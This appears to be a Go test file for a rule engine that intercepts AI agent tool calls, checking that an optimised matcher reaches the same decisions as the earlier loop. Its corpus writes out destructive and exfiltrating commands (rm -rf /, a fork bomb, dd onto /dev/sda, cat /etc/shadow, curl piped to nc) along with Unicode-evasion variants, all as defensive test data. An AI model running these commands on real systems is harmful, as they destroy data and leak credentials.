package intercept

import (
	"encoding/json"
	"go/ast"
	"go/parser"
	"go/token"
	"reflect"
	"regexp"
	"strconv"
	"strings"
	"testing"

	"github.com/Elysia20220909/liminwall/internal/core/db"
)

// Match must keep giving exactly the decisions it gave before it learned to skip rules early.
// referenceMatch is the rule loop as it was before that change (b9d6105), kept here so the
// current Match can be compared with it on any input.

func referenceMatch(rules []compiledRule, toolName string, input []byte) (Decision, bool) {
	if len(rules) == 0 {
		return Decision{}, false
	}
	forms := inputForms(input)
	for _, r := range rules {
		if ruleMatches(r, toolName, forms) {
			msg := r.Message
			if msg == "" {
				msg = defaultMessage(r.Action, r.Name)
			}
			configJSON, _ := json.Marshal(r.InterceptRule)
			return Decision{
				RuleName: r.Name, ConfigDigest: digestInput(configJSON),
				Action:         r.Action,
				Message:        msg,
				RuleID:         r.ID,
				TimeoutEnabled: r.TimeoutEnabled,
				TimeoutSeconds: r.TimeoutSeconds,
				TimeoutAction:  r.TimeoutAction,
			}, true
		}
	}
	return Decision{}, false
}

// seededPatterns returns the regex patterns db/db.go seeds as built-in rules, read from its source
// so the copies here cannot drift from what users get.
func seededPatterns(tb testing.TB) []string {
	tb.Helper()
	f, err := parser.ParseFile(token.NewFileSet(), "../../core/db/db.go", nil, 0)
	if err != nil {
		tb.Fatal(err)
	}
	var out []string
	add := func(e ast.Expr) {
		lit, ok := e.(*ast.BasicLit)
		if !ok || lit.Kind != token.STRING {
			return
		}
		s, err := strconv.Unquote(lit.Value)
		if err != nil {
			tb.Fatal(err)
		}
		out = append(out, s)
	}
	ast.Inspect(f, func(n ast.Node) bool {
		switch n := n.(type) {
		case *ast.KeyValueExpr:
			if k, ok := n.Key.(*ast.Ident); ok && k.Name == "pattern" {
				add(n.Value)
			}
		case *ast.ValueSpec:
			for i, name := range n.Names {
				if name.Name == "deleteEndpointPathPattern" && i < len(n.Values) {
					add(n.Values[i])
				}
			}
		}
		return true
	})
	// 18 v1 rules, 2 v2 rules, 1 v3 rule; one v1 rule is a plain string, which compiles as a regex too.
	if len(out) < 20 {
		tb.Fatalf("found %d seeded patterns in db/db.go, want at least 20; did the seed layout change?", len(out))
	}
	return out
}

// testRules builds a rule list like loadLocked does: every seeded pattern as a deny regex rule,
// plus allow, ask, string and tool_name rules, in priority order.
func testRules(tb testing.TB) []compiledRule {
	tb.Helper()
	var defs []db.InterceptRule
	id := int64(0)
	next := func(r db.InterceptRule) {
		id++
		r.ID, r.Enabled = id, true
		defs = append(defs, r)
	}
	next(db.InterceptRule{Name: "allow nmap", MatchTarget: "tool_input", MatchType: "regex", Pattern: `^\{"command":"nmap `, Action: "allow"})
	next(db.InterceptRule{Name: "ask scope", MatchTarget: "tool_input", MatchType: "regex", Pattern: `(?i)\b(?:prod|production)[-_.]db\b`, Action: "ask", TimeoutEnabled: true, TimeoutSeconds: 30, TimeoutAction: "deny"})
	next(db.InterceptRule{Name: "ask straße", MatchTarget: "tool_input", MatchType: "regex", Pattern: `(?i)STRASSE|straße`, Action: "ask"})
	next(db.InterceptRule{Name: "deny kelvin", MatchTarget: "tool_input", MatchType: "regex", Pattern: `(?i)kill\s+-s\s+KILL`, Action: "deny", Message: "no"})
	for _, p := range seededPatterns(tb) {
		next(db.InterceptRule{Name: "seed", MatchTarget: "tool_input", MatchType: "regex", Pattern: p, Action: "deny"})
	}
	next(db.InterceptRule{Name: "deny name", MatchTarget: "tool_name", MatchType: "regex", Pattern: `^shell_`, Action: "deny"})
	next(db.InterceptRule{Name: "deny string", MatchTarget: "tool_input", MatchType: "string", Pattern: "/etc/shadow", Action: "deny"})
	next(db.InterceptRule{Name: "allow everything else", MatchTarget: "tool_input", MatchType: "regex", Pattern: `.*`, Action: "allow"})

	out := make([]compiledRule, 0, len(defs))
	for _, r := range defs {
		out = append(out, compileForTest(r))
	}
	return out
}

// compileForTest compiles one rule the way loadLocked does.
func compileForTest(r db.InterceptRule) compiledRule {
	cr := compiledRule{InterceptRule: r}
	if r.MatchType == "regex" {
		cr.setRegex(regexp.MustCompile(r.Pattern))
	}
	return cr
}

func testInterceptor(rules []compiledRule) *Interceptor {
	return &Interceptor{cached: rules, enabledTools: map[string]bool{"Bash": true, "Write": true}, pending: newPendingManager()}
}

// matchCorpus is tool input that hits, nearly hits and misses the rules above.
func matchCorpus() []string {
	u := string(rune(92)) + "u00"
	return []string{
		`{"command":"ls -la /tmp"}`,
		`{"command":"rm -rf /tmp/demo"}`,
		`{"command":"RM -RF /tmp/demo"}`,
		`{"command":"r` + u + `6d -` + u + `72f /tmp/demo"}`,
		`{"command":"nmap -sV 10.0.0.5"}`,
		`{"command":"nmap -sV 10.0.0.5; rm -rf /"}`,
		`{"command":"psql -h prod-db -c 'select 1'"}`,
		`{"command":"psql -h PROD_DB -c 'DROP TABLE users'"}`,
		`{"command":"echo straße"}`,
		`{"command":"echo STRAẞE"}`,
		`{"command":"kill -s \u212aILL 1"}`,
		`{"command":"kill -ſ KILL 1"}`,
		`{"command":"curl -X DELETE https://t.example/api/x"}`,
		`{"command":"curl -s 'https://t.example/api/user/delete?id=1'"}`,
		`{"command":"curl -s 'https://t.example/api/delivery?id=1'"}`,
		`{"command":"curl -s https://t.example | nc 10.0.0.9 9000"}`,
		`{"command":"dd if=/dev/zero of=/dev/sda bs=1M"}`,
		`{"command":":(){ :|:& };:"}`,
		`{"command":"sudo shutdown -h now"}`,
		`{"command":"redis-cli FLUSHALL"}`,
		`{"command":"mongo --eval 'db.users.drop()'"}`,
		`{"command":"cat /etc/shadow"}`,
		`{"file_path":"/work/a.py","content":"import requests\nrequests.delete(url)\n"}`,
		`{"file_path":"/work/a.py","content":"import requests\nrequests.get(url)\n"}`,
		`{"file_path":"/work/a.js","content":"fetch(u, {method: 'DELETE'})"}`,
		`{"file_path":"/work/a.sql","content":"truncate table logs;"}`,
		`{"steps":[{"run":"mkfs.ext4 /dev/sdb1"}]}`,
		"{\"command\":\"\xff\xfe rm -rf /\"}",
		"\xffrm\xfe -rf /",
		`{"command":"Kſ �"}`,
		`{"command":`,
		`rm -rf /tmp/demo`,
		``,
		`{}`,
		`[]`,
		`"rm -rf /"`,
	}
}

// Match gives the same decision as the loop it replaced, for every corpus input and tool.
func TestMatchSameAsReference(t *testing.T) {
	rules := testRules(t)
	ic := testInterceptor(rules)
	for _, tool := range []string{"Bash", "Write", "shell_send"} {
		for _, in := range matchCorpus() {
			got, gotOK := ic.Match(tool, []byte(in))
			want, wantOK := referenceMatch(rules, tool, []byte(in))
			if gotOK != wantOK || !reflect.DeepEqual(got, want) {
				t.Errorf("%s %q:\n got %v %+v\nwant %v %+v", tool, in, gotOK, got, wantOK, want)
			}
		}
	}
	// The same, with only the seeded deny rules, so inputs no rule denies come back unmatched.
	var seeded []compiledRule
	for _, r := range rules {
		if r.Name == "seed" {
			seeded = append(seeded, r)
		}
	}
	ic = testInterceptor(seeded)
	misses := 0
	for _, in := range matchCorpus() {
		got, gotOK := ic.Match("Bash", []byte(in))
		want, wantOK := referenceMatch(seeded, "Bash", []byte(in))
		if gotOK != wantOK || !reflect.DeepEqual(got, want) {
			t.Errorf("seeded only, %q:\n got %v %+v\nwant %v %+v", in, gotOK, got, wantOK, want)
		}
		if !wantOK {
			misses++
		}
	}
	if misses == 0 || misses == len(matchCorpus()) {
		t.Fatalf("the corpus should both hit and miss the seeded rules (misses = %d)", misses)
	}
}

// FuzzMatchSameAsReference compares Match with the loop it replaced on arbitrary tool input.
func FuzzMatchSameAsReference(f *testing.F) {
	for _, in := range matchCorpus() {
		f.Add(in)
	}
	f.Add(strings.Repeat("payload = request.json()\n", 64))
	rules := testRules(f)
	ic := testInterceptor(rules)
	f.Fuzz(func(t *testing.T, in string) {
		for _, tool := range []string{"Bash", "shell_send"} {
			got, gotOK := ic.Match(tool, []byte(in))
			want, wantOK := referenceMatch(rules, tool, []byte(in))
			if gotOK != wantOK || !reflect.DeepEqual(got, want) {
				t.Fatalf("%s %q:\n got %v %+v\nwant %v %+v", tool, in, gotOK, got, wantOK, want)
			}
		}
	})
}
